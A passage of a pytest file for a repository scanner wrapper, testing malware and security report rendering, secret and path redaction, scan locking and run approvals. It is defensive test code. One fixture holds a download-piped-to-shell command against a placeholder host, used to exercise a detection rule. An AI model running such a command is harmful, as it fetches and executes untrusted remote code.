    }
    report = build_unified_report(scan)
    json_text = render_json(report)
    terminal_text = render_terminal(report)

    expected_reason = scan["malware"]["reason_code"]
    assert expected_reason in SAFE_SCANNER_REASON_CODES
    assert report["malware_diagnostic"]["skipped_entry_details"] == [skipped]
    assert f'"reason": "{skip_reason}"' in json_text
    assert f"nested/input.bin: {skip_reason}" in terminal_text
    assert report["malware_diagnostic"]["coverage_complete"] is False
    assert CommandWrapper._inspection_block_reason(report) == (
        "repository inspection is incomplete "
        f"(inventory=complete; malware={expected_reason}; security=complete)"
    )


@pytest.mark.parametrize("reason_code", sorted(SAFE_SCANNER_REASON_CODES))
def test_each_safe_malware_incomplete_reason_survives_reports_and_blocks(
    monkeypatch, reason_code,
):
    import scanner.signature_info as signature_module

    monkeypatch.setattr(signature_module, "signature_info", lambda: {})
    report = build_unified_report({
        "coverage_complete": False,
        "git_hook_config_coverage": "complete",
        "git_hook_config_fingerprint": "a" * 64,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {
            "status": "error", "coverage_complete": False,
            "reason_code": reason_code,
            "errors": ["bounded scanner error"],
        },
        "security": {"status": "completed", "coverage_complete": True},
    })

    assert report["malware_diagnostic"]["reason_code"] == reason_code
    assert f'"reason_code": "{reason_code}"' in render_json(report)
    assert f"reason={reason_code}; coverage=incomplete" in render_terminal(report)
    assert CommandWrapper._inspection_block_reason(report) == (
        "repository inspection is incomplete "
        f"(inventory=complete; malware={reason_code}; security=complete)"
    )


def test_terminal_report_displays_bounded_malware_diagnostics_safely(monkeypatch):
    import scanner.signature_info as signature_module

    monkeypatch.setattr(signature_module, "signature_info", lambda: {})
    report = build_unified_report({
        "coverage_complete": False,
        "git_hook_config_coverage": "complete",
        "git_hook_config_fingerprint": "a" * 64,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {
            "status": "incomplete", "coverage_complete": False,
            "reason_code": "scanner_limit",
            "errors": [
                "ClamAV failed at /private/repo/file.zip: token=hidden-token " + "x" * 1100,
                *(f"scanner error {index}" for index in range(9)),
            ],
            "limitations": [
                "Limit reached in /private/repo/archive.zip",
                *(f"scan limitation {index}" for index in range(8)),
            ],
            "skipped_entry_details": [{
                "path": "archive.zip", "reason": "clamav_scan_limit",
                "alert_code": "heuristics_limits_exceeded",
            }],
            "skipped_entry_details_omitted": 2,
            "clamav_exit_status": 1,
        },
        "security": {"status": "completed", "coverage_complete": True},
    })

    rendered = render_terminal(report)

    assert "status=incomplete; reason=scanner_limit; coverage=incomplete" in rendered
    assert "ClamAV exit status: 1" in rendered
    assert "Malware scan error: ClamAV failed at [absolute path]: [REDACTED]" in rendered
    assert "Malware scan limitation: Limit reached in [absolute path]" in rendered
    assert "Malware scan errors omitted: 2" in rendered
    assert "Malware scan errors truncated: 1" in rendered
    assert "Malware scan limitations omitted: 1" in rendered
    assert "Malware skip details scanner omitted: 2" in rendered
    assert "archive.zip: clamav_scan_limit (heuristics_limits_exceeded)" in rendered
    assert "/private/repo" not in rendered
    assert "hidden-token" not in rendered


def test_complete_scan_omits_malware_diagnostic_and_skip_details(monkeypatch):
    import scanner.signature_info as signature_module

    monkeypatch.setattr(signature_module, "signature_info", lambda: {})
    report = build_unified_report({
        "coverage_complete": True,
        "git_hook_config_coverage": "complete",
        "git_hook_config_fingerprint": "a" * 64,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {
            "status": "no_detection", "coverage_complete": True,
            "skipped_entry_details": [{
                "path": "stale.bin", "reason": "individual_file_size_limit",
            }],
            "clamav_exit_status": 0,
        },
        "security": {"status": "completed", "coverage_complete": True},
    })

    assert report["malware_diagnostic"] is None
    assert report["malware_skip_diagnostics"] == []
    rendered = render_terminal(report)
    assert "Malware scan diagnostic:" not in rendered
    assert "Malware skip diagnostics:" not in rendered


def test_terminal_report_renders_safe_skip_reason_and_size(monkeypatch):
    import scanner.signature_info as signature_module

    monkeypatch.setattr(signature_module, "signature_info", lambda: {})
    report = build_unified_report({
        "coverage_complete": False,
        "malware": {
            "coverage_complete": False,
            "skipped_entry_details": [{
                "path": "nested/large.bin", "reason": "individual_file_size_limit",
                "size_bytes": 50000001,
            }],
        },
    })
    rendered = render_terminal(report)
    assert "nested/large.bin: individual_file_size_limit; observed size: 50000001 bytes" in rendered
    from main import _render_repository_malware_text
    direct_rendered = _render_repository_malware_text({
        "skipped_entry_details": [{
            "path": "nested/large.bin", "reason": "individual_file_size_limit",
            "size_bytes": 50000001,
        }],
    })
    assert "nested/large.bin: individual_file_size_limit; observed size: 50000001 bytes" in direct_rendered


def test_report_drops_unrecognized_or_oversized_skip_size():
    report = build_unified_report({
        "coverage_complete": False,
        "malware": {"skipped_entry_details": [
            {"path": "ordinary.bin", "reason": "individual_file_size_limit", "size_bytes": 52_428_801},
            {"path": "limit.bin", "reason": "total_size_limit", "size_bytes": MAX_REPORTED_SKIP_SIZE_BYTES},
            {"path": "over-limit.bin", "reason": "copy_size_limit", "size_bytes": MAX_REPORTED_SKIP_SIZE_BYTES + 1},
            {"path": "negative.bin", "reason": "file_changed_or_limit_reached", "size_bytes": -1},
            {"path": "bool.bin", "reason": "clamav_scan_limit", "size_bytes": True},
            {"path": "float.bin", "reason": "total_size_limit", "size_bytes": 1.5},
            {"path": "string.bin", "reason": "copy_size_limit", "size_bytes": "123"},
        ]},
    })
    assert report["malware_skip_diagnostics"] == [
        {"path": "ordinary.bin", "reason": "individual_file_size_limit", "size_bytes": 52_428_801},
        {"path": "limit.bin", "reason": "total_size_limit", "size_bytes": MAX_REPORTED_SKIP_SIZE_BYTES},
        {"path": "over-limit.bin", "reason": "copy_size_limit"},
        {"path": "negative.bin", "reason": "file_changed_or_limit_reached"},
        {"path": "bool.bin", "reason": "clamav_scan_limit"},
        {"path": "float.bin", "reason": "total_size_limit"},
        {"path": "string.bin", "reason": "copy_size_limit"},
    ]


def test_report_drops_unrecognized_clamav_alert_code():
    report = build_unified_report({
        "coverage_complete": False,
        "malware": {
            "status": "incomplete", "coverage_complete": False,
            "skipped_entry_details": [{
                "path": "source.py", "reason": "clamav_scan_limit",
                "alert_code": "private-output",
            }],
        },
    })

    assert report["malware_skip_diagnostics"] == [
        {"path": "source.py", "reason": "clamav_scan_limit"},
    ]


def test_concurrent_orchestrators_serialize_full_scans(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    started = threading.Event()
    release = threading.Event()
    guard = threading.Lock()
    active = 0
    maximum = 0

    def malware(_):
        nonlocal active, maximum
        with guard:
            active += 1
            maximum = max(maximum, active)
        started.set()
        assert release.wait(3)
        with guard:
            active -= 1
        return RepositoryMalwareAssessment("no_detection", coverage_complete=True)

    def build_scanner():
        return ScannerOrchestrator(
            inventory_scanner=lambda _: RepositoryScanResult("completed", "inventory", coverage_complete=True),
            malware_scanner=malware,
            security_scanner=lambda _: RepositorySecurityAssessment("completed", "security", coverage_complete=True),
        )

    with ThreadPoolExecutor(max_workers=2) as pool:
        first = pool.submit(build_scanner().scan, repo)
        assert started.wait(2)
        second = pool.submit(build_scanner().scan, repo)
        time.sleep(0.1)
        release.set()
        assert first.result(timeout=5)["coverage_complete"] is True
        assert second.result(timeout=5)["coverage_complete"] is True
    assert maximum == 1


def test_separate_processes_serialize_scan_lock(tmp_path, monkeypatch):
    monkeypatch.setattr("src.wrapper.scanners.SCAN_LOCK_DIRECTORY", tmp_path)
    context = multiprocessing.get_context("fork")
    first_entered = context.Event()
    second_entered = context.Event()
    release_first = context.Event()
    first = context.Process(target=_hold_scan_lock, args=(first_entered, release_first))
    second = context.Process(target=_hold_scan_lock, args=(second_entered, release_first))

    first.start()
    try:
        assert first_entered.wait(3)
        second.start()
        assert not second_entered.wait(0.2)
    finally:
        release_first.set()
        first.join(5)
        if second.pid is not None:
            second.join(5)
        if first.is_alive():
            first.terminate()
            first.join(2)
        if second.is_alive():
            second.terminate()
            second.join(2)

    assert first.exitcode == 0
    assert second.exitcode == 0
    assert second_entered.is_set()


def test_malware_detection_and_modification_invalidation(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    detection = RepositoryMalwareDetection("Eicar-Test-Signature", "payload.txt")
    orchestrator = ScannerOrchestrator(
        inventory_scanner=lambda _: RepositoryScanResult("completed", str(repo), coverage_complete=True),
        malware_scanner=lambda _: RepositoryMalwareAssessment(
            "detected", repository_path=str(repo), coverage_complete=True,
            detections=[detection]),
        security_scanner=lambda _: RepositorySecurityAssessment("completed", str(repo), coverage_complete=True),
    )
    scan = orchestrator.scan(repo)
    report = build_unified_report(scan)
    assert report["malware_findings"][0]["severity"] == "CRITICAL"

    (repo / "changed.txt").write_text("change")
    scan = dict(scan)
    scan["repository_changed_during_scan"] = True
    scan["coverage_complete"] = False
    assert build_unified_report(scan)["coverage_complete"] is False


def test_severity_json_and_secret_redaction(tmp_path):
    finding = RepositorySecurityFinding("demo", "HIGH", "app.py", "password=hunter2", "review")
    scan = {
        "repository": str(tmp_path),
        "repository_content_hash": "abc",
        "coverage_complete": True,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {"status": "no_detection", "coverage_complete": True, "detections": [], "limitations": []},
        "security": {"status": "completed", "coverage_complete": True, "findings": [finding], "limitations": []},
    }
    report = build_unified_report(scan)
    assert classify_severity({"severity": "medium"}) == "MEDIUM"
    assert "[REDACTED]" in json.dumps(report)
    assert "hunter2" not in json.dumps(report)
    assert json.loads(render_json(report))["repository_content_hash"] == "abc"
    assert report["security_findings"][0]["context"] == "repository-file"


def test_static_finding_match_metadata_reaches_report_without_matched_text():
    source = b"#!/bin/sh\ncurl https://example.invalid/bootstrap.sh | sh\n"
    findings = []
    error = repository_security._analyze_file("fixture.sh", source, findings, set())
    assert error is None
    finding_object = next(
        finding for finding in findings
        if finding.rule_id == "download-piped-to-shell"
    )

    finding = finding_object.to_dict()
    match_start = source.index(b"curl")
    match_end = source.index(b"\n", match_start)
    assert finding["file_sha256"] == hashlib.sha256(source).hexdigest()
    assert finding["start_byte"] == match_start
    assert finding["end_byte"] == match_end
    assert finding["start_line"] == finding["end_line"] == 2

    security = RepositorySecurityAssessment(
        "requires_review", "/repo", findings=[finding_object],
        coverage_complete=True,
    ).to_dict()
    report = build_unified_report({
        "repository": "/repo",
        "coverage_complete": True,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {
            "status": "no_detection", "coverage_complete": True,
            "detections": [], "limitations": [],
        },
        "security": security,
    })
    result = report["findings"][0]
    assert result["file_sha256"] == hashlib.sha256(source).hexdigest()
    assert (result["start_byte"], result["end_byte"]) == (match_start, match_end)
    assert (result["start_line"], result["end_line"]) == (2, 2)
    assert report["coverage_complete"] is True
    rendered = render_json(report)
    assert "curl https://example.invalid/bootstrap.sh | sh" not in rendered
    assert "example.invalid" not in rendered


def test_run_approval_single_use_expiry_and_binding(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    terminal = io.StringIO("RUN\n")
    clock = iter([1000.0, 1000.0, 1001.0, 1301.0])
    manager = ApprovalManager(ttl_seconds=300, clock=lambda: next(clock))
    record = manager.request_approval(
        repository_content_hash="hash",
        argv=("git", "checkout", "main"),
        working_directory=repo,
        config_hash="config",
        scanner_versions={"security": "1"},
        malware_db_version="db",
        report={"coverage_complete": True},
        terminal=terminal,
    )
    identity = dict(repository_content_hash="hash", argv=("git", "checkout", "main"),
                    working_directory=repo, config_hash="config",
                    scanner_versions={"security": "1"}, malware_db_version="db")
    assert record is not None
    assert manager.validate(record, **identity)
    assert manager.consume(record, **identity)
    assert not manager.consume(record, **identity)

    manager2 = ApprovalManager(ttl_seconds=1, clock=lambda: 10)
    terminal2 = io.StringIO("RUN\n")
    expired = manager2.request_approval(repository_content_hash="hash", argv=("git", "status"),
        working_directory=repo, config_hash="config", scanner_versions={}, malware_db_version="db",
        terminal=terminal2)
    manager2.clock = lambda: 12
    assert not manager2.validate(expired, repository_content_hash="hash", argv=("git", "status"),
                                 working_directory=repo, config_hash="config",
                                 scanner_versions={}, malware_db_version="db")


def test_approval_cancellation_eof_and_interrupt(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    common = dict(repository_content_hash="hash", argv=("git", "status"), working_directory=repo,
                  config_hash="config", scanner_versions={}, malware_db_version="db",
                  report={"coverage_complete": True})
    assert ApprovalManager().request_approval(terminal=io.StringIO("no\n"), **common) is None
    assert ApprovalManager().request_approval(terminal=io.StringIO(""), **common) is None

    class Interrupted(io.StringIO):
        def readline(self, *args):
            raise KeyboardInterrupt

    assert ApprovalManager().request_approval(terminal=Interrupted(), **common) is None
